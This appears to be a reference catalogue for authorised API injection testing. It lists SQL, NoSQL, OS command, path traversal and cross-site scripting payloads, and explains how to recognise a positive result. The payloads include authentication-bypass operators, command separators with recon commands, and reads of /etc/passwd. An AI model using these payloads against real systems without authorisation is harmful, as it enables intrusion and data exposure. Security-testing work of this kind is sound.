# Injection payload families

The catalogue behind `api-injection-review`. Use it to decide what to send and, more
importantly, what a positive result looks like. Active testing needs an authorised
target — a test harness, a local lab, or an engagement with written scope.

## What a positive result looks like

- A response that comes from the supporting system rather than the application: a
  database syntax error, an OS error, a file-system message.
- A status code or body that differs from the baseline for one payload family only.
- A response that takes noticeably longer, which is how blind and time-based
  variants show themselves.
- A successful response where a failure was expected — an authentication bypass, a
  record returned that should not exist, a file's contents in the body.

## SQL

Metacharacters that reveal whether input reaches the parser:

```
' OR 1=1-- -
' OR 1=0-- -
' ''
''
'"
;
-- -
'
"
\
%00
```

A payload that fails (`OR 1=0`) is as useful as one that succeeds: a database error
in the response proves the input reached the database unsanitised.

Watch for places parameterisation is usually absent: `ORDER BY` column names, `LIMIT`
and `OFFSET` values, `IN` lists built by joining strings, and dynamic table names.

## NoSQL

Operator injection, most often against MongoDB-style query languages:

```
{"$gt": ""}
{"$gt": -1}
{"$ne": ""}
{"$ne": -1}
{"$nin": 1}
{"$nin": [1]}
{"$where": "sleep(1000)"}
|| '1'=='1'
'||'1'=='1';//
```

The classic result is an authentication bypass: a password field that accepts an
object turns "password equals X" into "password is not empty".

Also test the same payload in a URL-encoded form (`%24ne`), and test type confusion
directly — send an array where a string is documented.

## OS command

Command separators, followed by a command:

```
|  ||  &  &&  ;  '  "  '"
```

Commands worth trying, by platform:

| Platform | Command | Shows |
|---|---|---|
| Windows | `whoami` | Current user |
| Windows | `ver` | OS version |
| Windows | `dir` | Directory contents |
| Windows | `ipconfig` | Network configuration |
| Windows | `echo %CD%` | Working directory |
| Linux / Unix | `whoami` | Current user |
| Linux / Unix | `uname -a` | OS and kernel |
| Linux / Unix | `ls` | Directory contents |
| Linux / Unix | `ifconfig` | Network configuration |
| Linux / Unix | `pwd` | Working directory |

Targets: query strings, body parameters, headers, file names, and any request that
already produced an error mentioning the operating system.

## Path traversal and file inclusion

```
../
../../
....//
%2e%2e%2f
/etc/passwd
C:\Windows\win.ini
```

A parameter such as `?show=/etc/passwd` returning the file's contents is a direct
read. Also check upload paths: a file written into a directory the web server serves
is a shell, not a disclosure.

## Cross-site scripting through an API

Payloads that show whether input is rendered rather than encoded:

```
<script>alert(1)</script>
<script>alert("xss")</script>
<%00script>alert(1)</%00script>
SCRIPT>alert("XSS");///SCRIPT>
```

Variation matters: null bytes, case changes and encoding bypass naive filters.

The API-specific question is where the value ends up. Prime candidates are requests
whose data is displayed in a web application: profile updates, social interactions,
product or content edits, forum and comment posts. After a successful response,
load the page that renders the data and check whether the payload executed.

## Cross-API scripting

The same payloads, aimed at a different victim: an API whose output is consumed by
a third-party application — a partner integration, an embedded widget, a newsfeed, a
webhook consumer.

Ask where this API's data goes after it leaves. If a partner renders it without
encoding, the finding belongs to the integration, and the fix has to be agreed
between both sides.

## Type confusion

Not a payload family but the most common API-specific enabler:

- A string field receiving an object, an array, a number where a string is declared,
  or `null`.
- A numeric field receiving a huge number, a negative number, a decimal where an
  integer is declared, or a string of letters.
- A boolean field receiving `"false"` as a string, which many languages coerce to
  true.

Each of these changes what the downstream code does. Test them deliberately rather
than as an afterthought.
